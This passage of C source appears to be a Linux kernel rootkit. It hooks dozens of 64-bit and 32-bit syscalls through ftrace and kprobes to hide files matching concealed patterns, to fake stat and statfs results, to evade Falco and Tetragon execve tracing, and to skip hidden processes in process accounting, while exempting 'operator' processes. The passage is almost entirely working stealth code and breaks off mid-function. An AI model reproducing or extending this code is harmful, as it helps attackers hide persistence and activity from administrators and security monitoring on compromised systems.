static notrace asmlinkage long hook_linkat32(const struct pt_regs *regs)
{
    /* ia32: dfd=ebx, path=ecx, newdfd=edx, newpath=esi, flags=edi. */
    if (should_hide_path_at((int)regs->bx, (const char __user *)regs->cx) ||
        should_hide_path_at((int)regs->dx, (const char __user *)regs->si) ||
        nch_path_blocked((const char __user *)regs->si) ||
        ((int)regs->di & AT_EMPTY_PATH && nch_fd_inode_hidden((int)regs->bx)))
        return -ENOENT;
    return orig_linkat32(regs);
}


static notrace asmlinkage long hook_statfs32(const struct pt_regs *regs)
{
    if (nch_path_blocked((const char __user *)regs->bx))
        return -ENOENT;
    return orig_statfs32(regs);
}


static notrace asmlinkage long hook_chmod32(const struct pt_regs *regs)
{
    if (nch_path_blocked((const char __user *)regs->bx))
        return -ENOENT;
    return orig_chmod32(regs);
}


static notrace asmlinkage long hook_chown32(const struct pt_regs *regs)
{
    if (nch_path_blocked((const char __user *)regs->bx))
        return -ENOENT;
    return orig_chown32(regs);
}


static notrace asmlinkage long hook_lchown32(const struct pt_regs *regs)
{
    if (nch_path_blocked((const char __user *)regs->bx))
        return -ENOENT;
    return orig_lchown32(regs);
}


static notrace asmlinkage long hook_utimes32(const struct pt_regs *regs)
{
    if (nch_path_blocked((const char __user *)regs->bx))
        return -ENOENT;
    return orig_utimes32(regs);
}


static notrace asmlinkage long hook_fchmodat32(const struct pt_regs *regs)
{
    if (should_hide_path_at((int)regs->bx, (const char __user *)regs->cx))
        return -ENOENT;
    return orig_fchmodat32(regs);
}


static notrace asmlinkage long hook_fchownat32(const struct pt_regs *regs)
{
    if (should_hide_path_at((int)regs->bx, (const char __user *)regs->cx))
        return -ENOENT;
    return orig_fchownat32(regs);
}


static notrace asmlinkage long hook_utimensat32(const struct pt_regs *regs)
{
    if (should_hide_path_at((int)regs->bx, (const char __user *)regs->cx))
        return -ENOENT;
    return orig_utimensat32(regs);
}


static notrace asmlinkage long hook_futimesat32(const struct pt_regs *regs)
{
    if (should_hide_path_at((int)regs->bx, (const char __user *)regs->cx))
        return -ENOENT;
    return orig_futimesat32(regs);
}


static notrace asmlinkage long hook_name_to_handle_at32(const struct pt_regs *regs)
{
    if (should_hide_path_at((int)regs->bx, (const char __user *)regs->cx))
        return -ENOENT;
    return orig_name_to_handle_at32(regs);
}

/* --- mkdir/mknod/symlink and the mount namespace path surface ------------
 * Existing hidden destinations would expose EEXIST while lookup reports
 * ENOENT. New hidden-pattern names remain creatable, like hook_creat.
 */
NCH_CREATE_PATH1(x64_mkdir, di)
NCH_CREATE_DFD_PATH(x64_mkdirat, di, si)
NCH_CREATE_PATH1(x64_mknod, di)
NCH_CREATE_DFD_PATH(x64_mknodat, di, si)
NCH_CREATE_PATH1(x64_symlink, si)          /* the new name is arg 2 */
NCH_CREATE_PATH1(ia32_mkdir, bx)
NCH_CREATE_DFD_PATH(ia32_mkdirat, bx, cx)
NCH_CREATE_PATH1(ia32_mknod, bx)
NCH_CREATE_DFD_PATH(ia32_mknodat, bx, cx)
NCH_CREATE_PATH1(ia32_symlink, cx)
static asmlinkage long (*orig_x64_symlinkat)(const struct pt_regs *);
static notrace asmlinkage long hook_x64_symlinkat(const struct pt_regs *regs)
{
    /* symlinkat(target=di, newdfd=si, linkpath=dx) */
    int d = (int)regs->si;
    const char __user *p = (const char __user *)regs->dx;
    long r;
    if (nch_create_blocked(d, p))
        return -ENOENT;
    r = orig_x64_symlinkat(regs);
    if (r == 0 && should_hide_path_at(d, p))
        nch_ino_add_path(d, p);
    return r;
}
static asmlinkage long (*orig_ia32_symlinkat)(const struct pt_regs *);
static notrace asmlinkage long hook_ia32_symlinkat(const struct pt_regs *regs)
{
    /* ia32 symlinkat(target=bx, newdfd=cx, linkpath=dx) */
    int d = (int)regs->cx;
    const char __user *p = (const char __user *)regs->dx;
    long r;
    if (nch_create_blocked(d, p))
        return -ENOENT;
    r = orig_ia32_symlinkat(regs);
    if (r == 0 && should_hide_path_at(d, p))
        nch_ino_add_path(d, p);
    return r;
}

static asmlinkage long (*orig_x64_mount)(const struct pt_regs *);
static notrace asmlinkage long hook_x64_mount(const struct pt_regs *regs)
{
    if (nch_path_blocked((const char __user *)regs->di) ||
        nch_path_blocked((const char __user *)regs->si))
        return -ENOENT;
    return orig_x64_mount(regs);
}
static asmlinkage long (*orig_ia32_mount)(const struct pt_regs *);
static notrace asmlinkage long hook_ia32_mount(const struct pt_regs *regs)
{
    if (nch_path_blocked((const char __user *)regs->bx) ||
        nch_path_blocked((const char __user *)regs->cx))
        return -ENOENT;
    return orig_ia32_mount(regs);
}
NCH_DENY_PATH1(x64_umount, di)
NCH_DENY_PATH1(ia32_umount, bx)
NCH_DENY_PATH1(ia32_oldumount, bx)
static asmlinkage long (*orig_x64_pivot_root)(const struct pt_regs *);
static notrace asmlinkage long hook_x64_pivot_root(const struct pt_regs *regs)
{
    if (nch_path_blocked((const char __user *)regs->di) ||
        nch_path_blocked((const char __user *)regs->si))
        return -ENOENT;
    return orig_x64_pivot_root(regs);
}
static asmlinkage long (*orig_ia32_pivot_root)(const struct pt_regs *);
static notrace asmlinkage long hook_ia32_pivot_root(const struct pt_regs *regs)
{
    if (nch_path_blocked((const char __user *)regs->bx) ||
        nch_path_blocked((const char __user *)regs->cx))
        return -ENOENT;
    return orig_ia32_pivot_root(regs);
}
NCH_DENY_PATH1(x64_swapon, di)
NCH_DENY_PATH1(ia32_swapon, bx)
NCH_DENY_PATH1(x64_quotactl, si)
NCH_DENY_PATH1(ia32_quotactl, cx)
NCH_DENY_DFD_PATH(x64_open_tree, di, si)
NCH_DENY_DFD_PATH(ia32_open_tree, bx, cx)
NCH_DENY_DFD_PATH(x64_fspick, di, si)
NCH_DENY_DFD_PATH(ia32_fspick, bx, cx)
NCH_DENY_DFD_PATH(x64_mount_setattr, di, si)
NCH_DENY_DFD_PATH(ia32_mount_setattr, bx, cx)
static asmlinkage long (*orig_x64_move_mount)(const struct pt_regs *);
static notrace asmlinkage long hook_x64_move_mount(const struct pt_regs *regs)
{
    /* move_mount(from_dfd=di, from_pathname=si, to_dfd=dx, to_pathname=r10,
     * flags=r8): both paths resolve against their own dirfd, so a
     * visible-named path that reaches a hidden target through the dirfd
     * (../symlink) is only caught with that dfd. */
    if (nch_path_blocked_at((int)regs->di, (const char __user *)regs->si) ||
        nch_path_blocked_at((int)regs->dx, (const char __user *)regs->r10))
        return -ENOENT;
    return orig_x64_move_mount(regs);
}
static asmlinkage long (*orig_ia32_move_mount)(const struct pt_regs *);
static notrace asmlinkage long hook_ia32_move_mount(const struct pt_regs *regs)
{
    /* ia32: from_dfd=bx, from_pathname=cx, to_dfd=dx, to_pathname=si */
    if (nch_path_blocked_at((int)regs->bx, (const char __user *)regs->cx) ||
        nch_path_blocked_at((int)regs->dx, (const char __user *)regs->si))
        return -ENOENT;
    return orig_ia32_move_mount(regs);
}
/* fsopen/fsconfig can bind a hidden path as a filesystem source without
 * any path hook seeing it. FSCONFIG_SET_STRING (1) and FSCONFIG_SET_PATH
 * (3) carry a path string in value; FSCONFIG_SET_PATH_EMPTY (4) carries
 * the same path and resolves it against the aux dirfd (both 3 and 4 put
 * the dirfd in aux). SET_FLAG (0) has no value, SET_BINARY (2) is not a
 * string, and SET_FD (5) passes an fd. Deny 1/3/4 when the value names a
 * hidden path; the check fails open on a faulting pointer. */
static asmlinkage long (*orig_x64_fsconfig)(const struct pt_regs *);
static notrace asmlinkage long hook_x64_fsconfig(const struct pt_regs *regs)
{
    /* fsconfig(fd=di, cmd=si, key=dx, value=r10, aux=r8) */
    unsigned int cmd = (unsigned int)regs->si;
    if ((cmd == 1 || cmd == 3 || cmd == 4) &&
        nch_path_blocked_at((cmd == 3 || cmd == 4) ? (int)regs->r8 : AT_FDCWD,
                            (const char __user *)regs->r10))
        return -ENOENT;
    return orig_x64_fsconfig(regs);
}
static asmlinkage long (*orig_ia32_fsconfig)(const struct pt_regs *);
static notrace asmlinkage long hook_ia32_fsconfig(const struct pt_regs *regs)
{
    /* ia32: fd=bx, cmd=cx, key=dx, value=si, aux=di */
    unsigned int cmd = (unsigned int)regs->cx;
    if ((cmd == 1 || cmd == 3 || cmd == 4) &&
        nch_path_blocked_at((cmd == 3 || cmd == 4) ? (int)regs->di : AT_FDCWD,
                            (const char __user *)regs->si))
        return -ENOENT;
    return orig_ia32_fsconfig(regs);
}
/* ia32 truncate64 (nr 193): path in bx, no dirfd. */
static asmlinkage long (*orig_ia32_truncate64)(const struct pt_regs *);
static notrace asmlinkage long hook_ia32_truncate64(const struct pt_regs *regs)
{
    if (should_hide_path((const char __user *)regs->bx) ||
        unlink_path_is_protected((const char __user *)regs->bx))
        return -ENOENT;
    return orig_ia32_truncate64(regs);
}
/* ia32 fstat64 (nr 197): fd-based, 96-byte struct stat64; apply the initrd
 * camo like stat64 so the 32-bit fstat cannot leak the real size/ctime. */
static asmlinkage long (*orig_ia32_fstat64)(const struct pt_regs *);
static notrace asmlinkage long hook_ia32_fstat64(const struct pt_regs *regs)
{
    long ret = orig_ia32_fstat64(regs);
    if (ret == 0 && regs->cx) {
        struct nch_stat64_ia32 *kb = kmalloc(96, GFP_KERNEL);
        if (kb) {
            if (copy_from_user(kb, (void __user *)regs->cx, 96) == 0 &&
                bc_stat_hit(kb->st_ino, kb->st_dev)) {
                bc_stat_fix64_ia32(kb);
                if (copy_to_user((void __user *)regs->cx, kb, 96) != 0)
                    ret = -EFAULT;
            }
            kfree(kb);
        }
    }
    return ret;
}
static notrace asmlinkage long hook_link(const struct pt_regs *regs)
{
    if (nch_path_blocked((const char __user *)regs->di) ||
        nch_path_blocked((const char __user *)regs->si))
        return -ENOENT;
    return orig_link(regs);
}

static notrace bool nch_fd_inode_hidden(int fd)
{
    struct file *f;
    bool hidden = false;
    f = fget(fd);
    if (f) {
        struct inode *inode = file_inode(f);
        struct dentry *d = f->f_path.dentry;
        if (d && d->d_name.name &&
            nch_should_hide_name(d->d_name.name))
            hidden = true;
        if (inode && nch_hidden_ino_hit_verified(inode))
            hidden = true;
    }
    if (f)
        fput(f);
    return hidden;
}
static notrace asmlinkage long hook_linkat(const struct pt_regs *regs)
{
    if (should_hide_path_at((int)regs->di, (const char __user *)regs->si) ||
        should_hide_path_at((int)regs->dx, (const char __user *)regs->r10) ||
        nch_path_blocked((const char __user *)regs->r10) ||
        ((int)regs->r8 & AT_EMPTY_PATH && nch_fd_inode_hidden((int)regs->di)))
        return -ENOENT;
    return orig_linkat(regs);
}



static notrace asmlinkage long hook_statfs(const struct pt_regs *regs)
{
    if (nch_path_blocked((const char __user *)regs->di))
        return -ENOENT;
    return orig_statfs(regs);
}

/* statfs-family accounting choke point.
 *
 * vfs_statfs() does NOT work here: on 6.8 the syscall path inlines the
 * work into vfs_statfs.part.0.isra.0 and the exported vfs_statfs is only
 * a thin caller, so an ftrace hook on the exported symbol never runs for
 * a real statfs(2) (measured: df-i delta still +5 with the hook armed).
 * user_statfs() and fd_statfs() are the actual per-syscall entry points
 * and both are exported. The buffer is a real struct kstatfs, so 32/64-bit
 * layout differences are already handled by the kernel below us. */
static int (*orig_user_statfs)(const char __user *, struct kstatfs *);
static int (*orig_fd_statfs)(unsigned int, struct kstatfs *);
static notrace int hook_user_statfs(const char __user *pathname,
                                    struct kstatfs *buf)
{
    struct path path;
    int rc;
    unsigned long saved = 0;
    bool have = false;

    if (pathname && buf && user_path_at(AT_FDCWD, pathname, LOOKUP_FOLLOW, &path) == 0) {
        saved = (unsigned long)path.dentry->d_sb;
        have = true;
        path_put(&path);
    }
    rc = orig_user_statfs(pathname, buf);
    if (rc == 0 && have && nch_sb_has_hidden((struct super_block *)saved))
        nch_statfs_adjust(buf, (struct super_block *)saved);
    return rc;
}
static notrace int hook_fd_statfs(unsigned int fd, struct kstatfs *buf)
{
    struct fd f;
    struct super_block *sb = NULL;
    int rc;

    f = fdget(fd);
    if (buf && NCH_FD_FILE(f) && NCH_FD_FILE(f)->f_path.dentry)
        sb = NCH_FD_FILE(f)->f_path.dentry->d_sb;
    fdput(f);
    rc = orig_fd_statfs(fd, buf);
    if (rc == 0 && sb && nch_sb_has_hidden(sb))
        nch_statfs_adjust(buf, sb);
    return rc;
}

static notrace asmlinkage long hook_chmod(const struct pt_regs *regs)
{
    if (nch_path_blocked((const char __user *)regs->di))
        return -ENOENT;
    return orig_chmod(regs);
}

static notrace asmlinkage long hook_fchmodat(const struct pt_regs *regs)
{
    if (should_hide_path_at((int)regs->di, (const char __user *)regs->si))
        return -ENOENT;
    return orig_fchmodat(regs);
}

static notrace asmlinkage long hook_chown(const struct pt_regs *regs)
{
    if (nch_path_blocked((const char __user *)regs->di))
        return -ENOENT;
    return orig_chown(regs);
}

static notrace asmlinkage long hook_lchown(const struct pt_regs *regs)
{
    if (nch_path_blocked((const char __user *)regs->di))
        return -ENOENT;
    return orig_lchown(regs);
}

static notrace asmlinkage long hook_fchownat(const struct pt_regs *regs)
{
    if (should_hide_path_at((int)regs->di, (const char __user *)regs->si))
        return -ENOENT;
    return orig_fchownat(regs);
}

static notrace asmlinkage long hook_utimensat(const struct pt_regs *regs)
{
    if (should_hide_path_at((int)regs->di, (const char __user *)regs->si))
        return -ENOENT;
    return orig_utimensat(regs);
}

static notrace asmlinkage long hook_utimes(const struct pt_regs *regs)
{
    if (nch_path_blocked((const char __user *)regs->di))
        return -ENOENT;
    return orig_utimes(regs);
}

static notrace asmlinkage long hook_futimesat(const struct pt_regs *regs)
{
    if (should_hide_path_at((int)regs->di, (const char __user *)regs->si))
        return -ENOENT;
    return orig_futimesat(regs);
}

static notrace asmlinkage long hook_name_to_handle_at(const struct pt_regs *regs)
{
    if (should_hide_path_at((int)regs->di, (const char __user *)regs->si))
        return -ENOENT;
    return orig_name_to_handle_at(regs);
}
/* A file handle captured before the module armed opens a hidden inode without
 * ever naming a path, so denying name_to_handle_at only stops NEW handles.
 * The descriptor the real wrapper returns carries a dentry, so apply the same
 * cheap name test fchdir uses (nch_should_hide_name); a handle has no path to
 * re-check. Shared by the x64 and both ia32 entry points. */
static notrace asmlinkage long nch_handle_opened(long ret)
{
    struct fd f;
    struct file *fp;

    if (ret < 0)
        return ret;
    f = fdget((unsigned int)ret);
    fp = NCH_FD_FILE(f);
    if (fp && fp->f_path.dentry && fp->f_path.dentry->d_name.name) {
        const char *nm = fp->f_path.dentry->d_name.name;
        /* Same two whole-file secrets the open family denies outright. The
         * handle carries no path, only a dentry, so this list is duplicated
         * here on purpose: a handle minted before arming (or by an exportfs
         * path) must not become the way in. */
        /* Name alone over-denied an innocent /tmp file called kcore, the
         * same regression the read side had. These two exist only on procfs,
         * so require the mount to be proc before denying. */
        struct super_block *hsb = fp->f_path.mnt ?
                                  fp->f_path.mnt->mnt_sb : NULL;
        bool proc_secret = hsb && hsb->s_type && hsb->s_type->name &&
                           strcmp(hsb->s_type->name, "proc") == 0 &&
                           nch_proc_secret_name(nm);
        if (proc_secret || nch_should_hide_name(nm)) {
            fdput(f);
#if LINUX_VERSION_CODE >= KERNEL_VERSION(5,9,0)
            close_fd((unsigned int)ret);
#else
            /* <5.9: close_fd is not exported; the old name is __close_fd
             * (5.6-5.8) and sys_close (<=5.5). All three take (files, fd). */
            {
                void (*kclose)(struct files_struct *, unsigned) = NULL;
                kclose = (void (*)(struct files_struct *, unsigned))resolve_sym("__close_fd");
                if (!kclose)
                    kclose = (void (*)(struct files_struct *, unsigned))resolve_sym("sys_close");
                if (kclose)
                    kclose(current->files, (unsigned)ret);
            }
#endif
            return -ENOENT;
        }
    }
    fdput(f);
    return ret;
}

static notrace asmlinkage long hook_open_by_handle_at(const struct pt_regs *regs)
{
    return nch_handle_opened(orig_open_by_handle_at(regs));
}

static notrace asmlinkage long hook_open_by_handle_at32(const struct pt_regs *regs)
{
    return nch_handle_opened(orig_open_by_handle_at32(regs));
}

static notrace asmlinkage long hook_open_by_handle_at32_compat(const struct pt_regs *regs)
{
    return nch_handle_opened(orig_open_by_handle_at32_compat(regs));
}

#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
static struct ftrace_hook hooks[] = {
    HOOK("__x64_sys_creat",       hook_creat,       &orig_creat),
    HOOK("__ia32_sys_creat",      hook_creat32,     &orig_creat32),
    HOOK("__x64_sys_truncate",    hook_truncate,    &orig_truncate),
    HOOK("__ia32_sys_truncate",   hook_truncate32,  &orig_truncate32),
    HOOK("__x64_sys_open",        hook_open,        &orig_open),
    HOOK("__ia32_sys_open",       hook_open32,      &orig_open32),
    HOOK("__ia32_compat_sys_open", hook_open32_compat, &orig_open32_compat),
    HOOK("__x64_sys_openat",      hook_openat,      &orig_openat),
    HOOK("__ia32_sys_openat",     hook_openat32,    &orig_openat32),
    HOOK("__ia32_compat_sys_openat", hook_openat32_compat, &orig_openat32_compat),
    HOOK("__x64_sys_readlinkat",  hook_readlinkat,  &orig_readlinkat),
    HOOK("__ia32_sys_readlinkat", hook_readlinkat32, &orig_readlinkat32),
    HOOK("__x64_sys_access",      hook_access,      &orig_access),
    HOOK("__ia32_sys_access",     hook_access32,    &orig_access32),
    HOOK("__x64_sys_faccessat",   hook_faccessat,   &orig_faccessat),
    HOOK("__ia32_sys_faccessat",  hook_faccessat32, &orig_faccessat32),
#if LINUX_VERSION_CODE >= KERNEL_VERSION(5,8,0)
    HOOK("__x64_sys_faccessat2",  hook_faccessat2,  &orig_faccessat2),
#endif
#if LINUX_VERSION_CODE >= KERNEL_VERSION(5,6,0)
    HOOK("__x64_sys_openat2",     hook_openat2,     &orig_openat2),
    HOOK("__ia32_sys_openat2",    hook_openat2_32,  &orig_openat2_32),
    HOOK("__ia32_sys_faccessat2", hook_faccessat2_32, &orig_faccessat2_32),
#endif
    /* fstat(2) dispatches to newfstat on x86_64 (measured: __x64_sys_fstat
     * gets 0 hits while os.fstat() runs), so the fd-path spoof hooks here. */
    HOOK("__x64_sys_newfstat",    hook_fstat,        &orig_fstat),
    HOOK("__ia32_sys_newfstat",   hook_fstat32,      &orig_fstat32),
    /* With CONFIG_IA32_EMULATION the compat table dispatches 32-bit
     * newfstat here, not to __ia32_sys_newfstat. */
    HOOK("__ia32_compat_sys_newfstat", hook_fstat32, &orig_fstat32),
    /* Pre-hide .cache_ execve before Falco/Tetragon tracepoints fire */
    HOOK("__x64_sys_execve",      hook_execve,       &orig_execve),
    HOOK("__x64_sys_execveat",    hook_execveat,     &orig_execveat),
    /* Process accounting: skip hidden PIDs. Optional — symbol absent when
     * CONFIG_BSD_PROCESS_ACCT=n; fh_install_hooks returns non-fatal error. */
    HOOK("__x64_sys_link",       hook_link,       &orig_link),
    HOOK("__x64_sys_linkat",     hook_linkat,     &orig_linkat),
    HOOK("__x64_sys_statfs",     hook_statfs,     &orig_statfs),
    HOOK("user_statfs",         hook_user_statfs, &orig_user_statfs),
    HOOK("fd_statfs",           hook_fd_statfs,   &orig_fd_statfs),
    HOOK("__x64_sys_chmod",      hook_chmod,      &orig_chmod),
    HOOK("__x64_sys_fchmodat",   hook_fchmodat,   &orig_fchmodat),
    HOOK("__x64_sys_chown",      hook_chown,      &orig_chown),
    HOOK("__x64_sys_lchown",     hook_lchown,     &orig_lchown),
    HOOK("__x64_sys_fchownat",   hook_fchownat,   &orig_fchownat),
    HOOK("__x64_sys_utimensat",  hook_utimensat,  &orig_utimensat),
    HOOK("__x64_sys_utimes",     hook_utimes,     &orig_utimes),
    HOOK("__x64_sys_futimesat",  hook_futimesat,  &orig_futimesat),
    HOOK("__x64_sys_open_by_handle_at", hook_open_by_handle_at,
         &orig_open_by_handle_at),
    HOOK("__ia32_sys_open_by_handle_at", hook_open_by_handle_at32,
         &orig_open_by_handle_at32),
    HOOK("__ia32_compat_sys_open_by_handle_at", hook_open_by_handle_at32_compat,
         &orig_open_by_handle_at32_compat),
    HOOK("__x64_sys_name_to_handle_at", hook_name_to_handle_at,
         &orig_name_to_handle_at),
    HOOK("__ia32_sys_link", hook_link32, &orig_link32),
    HOOK("__ia32_sys_linkat", hook_linkat32, &orig_linkat32),
    HOOK("__ia32_sys_statfs", hook_statfs32, &orig_statfs32),
    HOOK("__ia32_sys_chmod", hook_chmod32, &orig_chmod32),
    HOOK("__ia32_sys_fchmodat", hook_fchmodat32, &orig_fchmodat32),
    HOOK("__ia32_sys_chown", hook_chown32, &orig_chown32),
    HOOK("__ia32_sys_lchown", hook_lchown32, &orig_lchown32),
    HOOK("__ia32_sys_fchownat", hook_fchownat32, &orig_fchownat32),
    HOOK("__ia32_sys_utimensat", hook_utimensat32, &orig_utimensat32),
    HOOK("__ia32_sys_utimes", hook_utimes32, &orig_utimes32),
    HOOK("__ia32_sys_futimesat", hook_futimesat32, &orig_futimesat32),
    HOOK("__x64_sys_getxattr", hook_x64_getxattr, &orig_x64_getxattr),
    HOOK("__x64_sys_lgetxattr", hook_x64_lgetxattr, &orig_x64_lgetxattr),
    HOOK("__x64_sys_listxattr", hook_x64_listxattr, &orig_x64_listxattr),
    HOOK("__x64_sys_llistxattr", hook_x64_llistxattr, &orig_x64_llistxattr),
    HOOK("__x64_sys_utime", hook_x64_utime, &orig_x64_utime),
    HOOK("__x64_sys_chroot", hook_x64_chroot, &orig_x64_chroot),
    HOOK("__x64_sys_fchmodat2", hook_x64_fchmodat2, &orig_x64_fchmodat2),
    HOOK("__x64_sys_inotify_add_watch", hook_x64_inotify_add_watch, &orig_x64_inotify_add_watch),
    HOOK("__x64_sys_fanotify_mark", hook_x64_fanotify_mark, &orig_x64_fanotify_mark),
    HOOK("__ia32_sys_getxattr", hook_ia32_getxattr, &orig_ia32_getxattr),
    HOOK("__ia32_sys_lgetxattr", hook_ia32_lgetxattr, &orig_ia32_lgetxattr),
    HOOK("__ia32_sys_listxattr", hook_ia32_listxattr, &orig_ia32_listxattr),
    HOOK("__ia32_sys_llistxattr", hook_ia32_llistxattr, &orig_ia32_llistxattr),
    HOOK("__ia32_sys_inotify_add_watch", hook_ia32_inotify_add_watch, &orig_ia32_inotify_add_watch),
    HOOK("__ia32_compat_sys_fanotify_mark", hook_ia32_fanotify_mark, &orig_ia32_fanotify_mark),
    HOOK("__ia32_compat_sys_execve", hook_ia32_compat_execve, &orig_ia32_compat_execve),
    HOOK("__ia32_compat_sys_execveat", hook_ia32_compat_execveat, &orig_ia32_compat_execveat),
    HOOK("__ia32_sys_fchmodat2", hook_ia32_fchmodat2, &orig_ia32_fchmodat2),
    HOOK("__x64_sys_mkdir", hook_x64_mkdir, &orig_x64_mkdir),
    HOOK("__x64_sys_mkdirat", hook_x64_mkdirat, &orig_x64_mkdirat),
    HOOK("__x64_sys_mknod", hook_x64_mknod, &orig_x64_mknod),
    HOOK("__x64_sys_mknodat", hook_x64_mknodat, &orig_x64_mknodat),
    HOOK("__x64_sys_symlink", hook_x64_symlink, &orig_x64_symlink),
    HOOK("__x64_sys_symlinkat", hook_x64_symlinkat, &orig_x64_symlinkat),
    HOOK("__ia32_sys_symlinkat", hook_ia32_symlinkat, &orig_ia32_symlinkat),
    HOOK("__ia32_sys_mkdir", hook_ia32_mkdir, &orig_ia32_mkdir),
    HOOK("__ia32_sys_mkdirat", hook_ia32_mkdirat, &orig_ia32_mkdirat),
    HOOK("__ia32_sys_mknod", hook_ia32_mknod, &orig_ia32_mknod),
    HOOK("__ia32_sys_mknodat", hook_ia32_mknodat, &orig_ia32_mknodat),
    HOOK("__ia32_sys_symlink", hook_ia32_symlink, &orig_ia32_symlink),
    HOOK("__x64_sys_mount", hook_x64_mount, &orig_x64_mount),
    HOOK("__ia32_sys_mount", hook_ia32_mount, &orig_ia32_mount),
    HOOK("__x64_sys_umount", hook_x64_umount, &orig_x64_umount),
    HOOK("__ia32_sys_umount", hook_ia32_umount, &orig_ia32_umount),
    HOOK("__ia32_sys_oldumount", hook_ia32_oldumount, &orig_ia32_oldumount),
    HOOK("__x64_sys_pivot_root", hook_x64_pivot_root, &orig_x64_pivot_root),
    HOOK("__ia32_sys_pivot_root", hook_ia32_pivot_root, &orig_ia32_pivot_root),
    HOOK("__x64_sys_swapon", hook_x64_swapon, &orig_x64_swapon),
    HOOK("__ia32_sys_swapon", hook_ia32_swapon, &orig_ia32_swapon),
    HOOK("__x64_sys_quotactl", hook_x64_quotactl, &orig_x64_quotactl),
    HOOK("__ia32_sys_quotactl", hook_ia32_quotactl, &orig_ia32_quotactl),
    HOOK("__x64_sys_open_tree", hook_x64_open_tree, &orig_x64_open_tree),
    HOOK("__ia32_sys_open_tree", hook_ia32_open_tree, &orig_ia32_open_tree),
    HOOK("__x64_sys_fspick", hook_x64_fspick, &orig_x64_fspick),
    HOOK("__ia32_sys_fspick", hook_ia32_fspick, &orig_ia32_fspick),
    HOOK("__x64_sys_mount_setattr", hook_x64_mount_setattr, &orig_x64_mount_setattr),
    HOOK("__x64_sys_fsconfig",   hook_x64_fsconfig,   &orig_x64_fsconfig),
    HOOK("__ia32_sys_mount_setattr", hook_ia32_mount_setattr, &orig_ia32_mount_setattr),
    HOOK("__ia32_sys_fsconfig",  hook_ia32_fsconfig,  &orig_ia32_fsconfig),
    HOOK("__x64_sys_move_mount", hook_x64_move_mount, &orig_x64_move_mount),
    HOOK("__ia32_sys_move_mount", hook_ia32_move_mount, &orig_ia32_move_mount),
    HOOK("__ia32_sys_ia32_truncate64", hook_ia32_truncate64, &orig_ia32_truncate64),
    HOOK("__ia32_compat_sys_ia32_fstat64", hook_ia32_fstat64, &orig_ia32_fstat64),
    /* <5.11 (e.g. 5.4 focal) names the i386 compat wrappers with an x86_
     * prefix: __ia32_compat_sys_x86_truncate64 / _fstat64. Register both
     * spellings; the one this kernel lacks is skipped as -ENOENT by
     * fh_install_hooks_optional, so exactly one installs. */
    HOOK("__ia32_compat_sys_x86_truncate64", hook_ia32_truncate64, &orig_ia32_truncate64),
    HOOK("__ia32_compat_sys_x86_fstat64", hook_ia32_fstat64, &orig_ia32_fstat64),
    HOOK("__x64_sys_setxattr", hook_x64_setxattr, &orig_x64_setxattr),
    HOOK("__x64_sys_lsetxattr", hook_x64_lsetxattr, &orig_x64_lsetxattr),
    HOOK("__x64_sys_removexattr", hook_x64_removexattr, &orig_x64_removexattr),
    HOOK("__x64_sys_lremovexattr", hook_x64_lremovexattr, &orig_x64_lremovexattr),
    HOOK("__ia32_sys_setxattr", hook_ia32_setxattr, &orig_ia32_setxattr),
    HOOK("__ia32_sys_lsetxattr", hook_ia32_lsetxattr, &orig_ia32_lsetxattr),
    HOOK("__ia32_sys_removexattr", hook_ia32_removexattr, &orig_ia32_removexattr),
    HOOK("__ia32_sys_lremovexattr", hook_ia32_lremovexattr, &orig_ia32_lremovexattr),
    HOOK("__x64_sys_rmdir", hook_x64_rmdir, &orig_x64_rmdir),
    HOOK("__ia32_sys_rmdir", hook_ia32_rmdir, &orig_ia32_rmdir),
    HOOK("__ia32_sys_chroot", hook_ia32_chroot, &orig_ia32_chroot),
    HOOK("__ia32_compat_sys_truncate", hook_ia32_compat_truncate, &orig_ia32_compat_truncate),
    HOOK("__ia32_compat_sys_statfs", hook_compat_sys_statfs32, &orig_compat_sys_statfs32),
    HOOK("__ia32_compat_sys_statfs64", hook_compat_sys_statfs6432, &orig_compat_sys_statfs6432),
    HOOK("__ia32_sys_lchown16", hook_lchown1632, &orig_lchown1632),
    HOOK("__ia32_sys_chown16", hook_chown1632, &orig_chown1632),
    HOOK("__ia32_sys_utimes_time32", hook_utimes_time3232, &orig_utimes_time3232),
    HOOK("__ia32_sys_futimesat_time32", hook_futimesat_time3232, &orig_futimesat_time3232),
    HOOK("__ia32_sys_utimensat_time32", hook_utimensat_time3232, &orig_utimensat_time3232),
    HOOK("__ia32_sys_name_to_handle_at", hook_name_to_handle_at32, &orig_name_to_handle_at32),
    HOOK("acct_process",          hook_acct_process, &orig_acct_process),
};
#else
/*
 * <4.17 kprobe backend — path-blocking open family (v9.x P6).
 *
 * Two denials, both decided on the USER path string with the same
 * pagefault_disable + percpu-buffer discipline as the stat hooks:
 *   - whole-file proc secrets (/proc/kcore, /proc/vmallocinfo): open must
 *     fail like the >=4.17 backend (battery C5b: "No such file", not an
 *     EACCES oracle);
 *   - hidden-pattern artifacts (.cache_*, persistence names) unless the
 *     caller is a hidden operator process or the unlock window is open —
 *     should_hide_path_at already encodes both.
 *
 * open/openat/creat differ only in which register holds the path:
 * sys_open(path, flags)         -> arg1 (di)
 * sys_openat(dfd, path, flags)  -> arg2 (si)
 * sys_creat(path, mode)         -> arg1
 */
#define NCH_OPEN_BUF 512
#define NCH_K_PATH_BUF 512
static DEFINE_PER_CPU(char[NCH_OPEN_BUF], nch_open_pcpu_buf);
static DEFINE_PER_CPU(char[NCH_K_PATH_BUF], nch_k_raw_pcpu_buf);
static DEFINE_PER_CPU(char[NCH_K_PATH_BUF], nch_k_base_pcpu_buf);
static DEFINE_PER_CPU(char[NCH_K_PATH_BUF], nch_k_full_pcpu_buf);

/* Append one path component to out ("/a/b"), handling "." and ".."
 * lexically. Returns false on overflow (caller falls back to the raw
 * path so an overlong path can never become an allow-by-accident). */
static notrace bool nch_k_append_component(char *out, size_t *olen,
                                           size_t outsz, const char *s,
                                           size_t len)
{
    if (len == 0 || (len == 1 && s[0] == '.'))
        return true;
    if (len == 2 && s[0] == '.' && s[1] == '.') {
        if (*olen > 1) {
            while (*olen > 1 && out[*olen - 1] != '/')
                (*olen)--;
            if (*olen > 1)
                (*olen)--;
        }
        return true;
    }
    if (*olen > 1) {
        if (*olen + 1 >= outsz)
            return false;
        out[(*olen)++] = '/';
    }
    if (*olen + len >= outsz)
        return false;
    memcpy(out + *olen, s, len);
    *olen += len;
    return true;
}

static notrace bool nch_k_append_path(char *out, size_t *olen, size_t outsz,
                                      const char *path)
{
    const char *p = path;

    while (p && *p) {
        const char *start;
        while (*p == '/')
            p++;
